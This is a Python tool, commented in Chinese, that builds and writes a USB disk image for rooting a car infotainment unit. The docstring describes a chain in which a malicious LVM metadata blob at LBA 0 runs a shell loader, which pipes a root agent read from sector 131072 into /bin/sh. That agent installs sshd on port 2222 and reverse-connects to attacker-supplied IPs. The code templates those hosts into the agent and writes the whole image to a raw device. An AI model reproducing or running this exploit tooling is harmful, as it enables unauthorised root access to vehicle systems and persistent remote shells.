#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""300.12（AMD）车机：LVM PV 触发链启动盘（B_66030 + LBA 131072 root 代理）。

和 200.x 的 REMOVE_CMD 末扇区链（usbdisk.py / make_usb.py）是两条独立的路：

  200.x  : udev 解析 U 盘末尾 E:REMOVE_CMD → 用 curl 去 PC 拉 fixip.sh
  300.12 : 车机 udev 跑 lvm pvscan → 读到 U 盘 LBA 0 的 B_66030 恶意 PV 元数据
           → 执行 LBA 0 的 /bin/sh 加载器 → dd skip=131072 count=16 | setsid /bin/sh
           → LBA 131072 起的 8192 字节 root 代理 → 装 sshd:2222 + revwatch 反连

本模块只做「盘」：把 lvm/B_66030_blob.bin 写到 LBA 0..20、把 lvm/ssh_agent.sh
（按 --ips / --port 替换 REV_HOSTS / REV_PORT）写到 LBA 131072，整盘 128 MiB。

整盘写入会清空 U 盘（专用盘）。与 make_usb.py 的「只写末 512 字节」不同。

子命令（供 app 调用，输出 JSON）：
  --build [--ips "a b"] [--port 2222] [--out F]   生成 128 MiB 镜像
  --device DEV [--ips ...] --yes                  整盘写入 DEV（需 root）
  --inspect DEV                                   只读检查 DEV 是不是 LVM 启动盘
"""
import argparse
import hashlib
import json
import os
import pathlib
import re
import sys

HERE = pathlib.Path(__file__).resolve().parent
LVM_DIR = HERE / "lvm"
BLOB = LVM_DIR / "B_66030_blob.bin"
AGENT_TPL = LVM_DIR / "ssh_agent.sh"

IMG_SIZE = 128 * 1024 * 1024          # 128 MiB（262144 × 512B）
SECTOR = 512
AGENT_LBA = 131072                     # 64 MiB 处，加载器 dd skip=131072 count=16
AGENT_BYTES = 8192                     # 16 扇区
BLOB_BYTES = 10752                     # LBA 0..20（LBA0 加载器 + LVM 元数据）
BLOB_SHA256 = "2c04da1726c033708702cd8fe850fc7c1171e9297fbb23ef117185b49777122c"


def appdata_dir():
    """app 的私有目录（mac: ~/Library/Application Support/TeslaRootSSH；win: %APPDATA%\\TeslaRootSSH）。"""
    if os.name == "nt":
        base = os.environ.get("APPDATA") or os.path.expanduser("~")
        return os.path.join(base, "TeslaRootSSH")
    return os.path.expanduser("~/Library/Application Support/TeslaRootSSH")


def load_blob():
    b = BLOB.read_bytes()
    if len(b) != BLOB_BYTES or hashlib.sha256(b).hexdigest() != BLOB_SHA256:
        raise ValueError("lvm/B_66030_blob.bin 校验失败（长度 %d，应为 %d / sha %s）"
                         % (len(b), BLOB_BYTES, BLOB_SHA256[:16]))
    return b


def render_agent(hosts, port):
    """把 ssh_agent.sh 模板里的 REV_HOSTS / REV_PORT 换成实际值（与 kit build_ssh_variant 同款）。
    加载器只读 16 个扇区（8192 字节）：代理超长时从 REV_HOSTS 尾部丢 IP，直到塞得下。"""
    txt = AGENT_TPL.read_text(encoding="utf-8")
    hs = (hosts or "").split()
    if any(not re.fullmatch(r"[A-Za-z0-9 .:_-]*", h) for h in hs):
        raise ValueError("--ips 里有非法字符：%r" % hosts)
    if len(txt.encode("utf-8")) > AGENT_BYTES:
        raise ValueError("ssh_agent.sh 模板本身已超 8192 字节（%d）——加载器只读 16 个扇区"
                         % len(txt.encode("utf-8")))
    while True:
        cur = " ".join(hs)
        out = re.sub(r'(?m)^REV_HOSTS="[^"]*"$', 'REV_HOSTS="%s"' % cur, txt, count=1)
        if 'REV_HOSTS="%s"' % cur not in out:
            raise ValueError("ssh_agent.sh 里找不到 REV_HOSTS 行")
        if port is not None:
            if not (1 <= int(port) <= 65535):
                raise ValueError("--port 不合法：%r" % port)
            out = re.sub(r'(?m)^REV_PORT="[^"]*"$', 'REV_PORT="%d"' % int(port), out, count=1)
        agent = out.encode("ascii")
        if len(agent) <= AGENT_BYTES:
            return agent
        if not hs:
            raise ValueError("root 代理超过 8192 字节（%d）——加载器只读 16 个扇区" % len(agent))
        hs = hs[:-1]


def build_image(hosts="", port=2222):
    """返回 (128 MiB bytes, agent bytes)。blob 在 LBA0，agent 在 LBA 131072。"""
    blob = load_blob()
    agent = render_agent(hosts, port)
    raw = bytearray(IMG_SIZE)
    raw[:BLOB_BYTES] = blob
    off = AGENT_LBA * SECTOR
    raw[off:off + len(agent)] = agent
    return bytes(raw), agent


def _json(o):
    print(json.dumps(o, ensure_ascii=False))


def cmd_build(ips, port, out):
    hosts = " ".join(ips or [])
    raw, agent = build_image(hosts, port)
    p = out or os.path.join(appdata_dir(), "lvm_B_66030_usb.img")
    os.makedirs(os.path.dirname(p), exist_ok=True)
    with open(p, "wb") as f:
        f.write(raw)
    _json({"ok": True, "path": p, "size": len(raw), "sha256": hashlib.sha256(raw).hexdigest(),
           "hosts": hosts, "port": int(port), "agent_bytes": len(agent),
           "agent_sha256": hashlib.sha256(agent).hexdigest()})
    return 0


def cmd_inspect(dev):
    info = _disk_info(dev)
    sectors = info["total_bytes"] // SECTOR
    f = open(info["raw"], "rb")
    try:
        f.seek(0)
        head = f.read(BLOB_BYTES)
        f.seek(AGENT_LBA * SECTOR)
        agent = f.read(AGENT_BYTES)
    finally:
        f.close()
    is_blob = hashlib.sha256(head).hexdigest() == BLOB_SHA256
    hosts = ""
    if agent.startswith(b"#!/bin/sh"):
        m = re.search(rb'(?m)^REV_HOSTS="([^"]*)"$', agent)
        hosts = m.group(1).decode("ascii", "replace") if m else ""
    _json({"ok": True, "device": info["node"], "model": info["model"],
           "size_gb": round(info["total_bytes"] / 1e9, 1), "sectors": sectors,
           "is_lvm_boot": is_blob,
           "has_agent": bool(agent.startswith(b"#!/bin/sh")),
           "hosts": hosts,
           "agent_head": agent[:64].decode("ascii", "replace").split("\n")[0]})
    return 0


def _disk_info(dev):
    import usbdisk
    return usbdisk.disk_info(dev)


def cmd_write(dev, ips, port, yes):
    if not yes:
        _json({"ok": False, "msg": "需要 --yes 确认（整盘写入会清空该 U 盘）"})
        return 1
    hosts = " ".join(ips or [])
    raw, agent = build_image(hosts, port)
    try:
        info = _disk_info(dev)
        if info["total_bytes"] < IMG_SIZE:
            _json({"ok": False, "msg": "U 盘只有 %.1f MB（< 128 MiB），放不下 LVM 镜像"
                                        % (info["total_bytes"] / 1e6)})
            return 1
        import usbdisk
        um = usbdisk.unmount_volumes(dev)
        if um["after"]:
            _json({"ok": False, "msg": "卸载卷失败，仍有卷挂载：%s。请先在访达推出该 U 盘"
                                        % ", ".join(um["after"])})
            return 1
        f, used, _ = usbdisk.open_disk_write(info)
        try:
            with f:
                f.seek(0)
                step = 4 * 1024 * 1024
                for i in range(0, len(raw), step):
                    f.write(raw[i:i + step])
                f.flush()
                os.fsync(f.fileno())
        finally:
            pass
        # 回读校验：blob + agent
        g = open(info["raw"], "rb")
        try:
            g.seek(0)
            hb = g.read(BLOB_BYTES)
            g.seek(AGENT_LBA * SECTOR)
            ag = g.read(len(agent))
        finally:
            g.close()
        if hb != raw[:BLOB_BYTES] or ag != agent:
            _json({"ok": False, "msg": "回读校验失败（blob=%s / agent=%s）"
                                        % (hb == raw[:BLOB_BYTES], ag == agent)})
            return 1
        _json({"ok": True, "device": info["node"], "path": used, "hosts": hosts,
               "port": int(port), "size": IMG_SIZE, "agent_bytes": len(agent),
               "unmounted": um["before"]})
        return 0
    except PermissionError as e:
        _json({"ok": False, "msg": "写盘被内核拒绝：%s" % e})
        return 1
    except Exception as e:  # noqa: BLE001
        _json({"ok": False, "msg": str(e)})
        return 1


def merge_ips(sel, ips_arg):
    """REV_HOSTS 候选：--ips 显式值优先，其次 --nics 选中的网卡 IP，再补 netinfo 自动探测的私有 IP
    （与 make_fixip.py 的合并顺序一致：选中的排最前，revwatch 先试它）。"""
    out = []
    for x in (ips_arg or "").split() + (sel or "").split():
        if x and x not in out:
            out.append(x)
    try:
        from netinfo import pc_ips
        for x in pc_ips():
            if x not in out:
                out.append(x)
    except Exception:
        pass
    return out


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--build", action="store_true")
    ap.add_argument("--ips", default="")
    ap.add_argument("--nics", default="")
    ap.add_argument("--port", type=int, default=2222)
    ap.add_argument("--out")
    ap.add_argument("--device")
    ap.add_argument("--inspect")
    ap.add_argument("--yes", action="store_true")
    a = ap.parse_args()
    ips = merge_ips(a.nics, a.ips) if not a.ips else a.ips.split()
    if a.build:
        return cmd_build(ips, a.port, a.out)
    if a.inspect:
        return cmd_inspect(a.inspect)
    if a.device:
        return cmd_write(a.device, ips, a.port, a.yes)
    ap.print_help()
    return 0


if __name__ == "__main__":
    sys.exit(main())
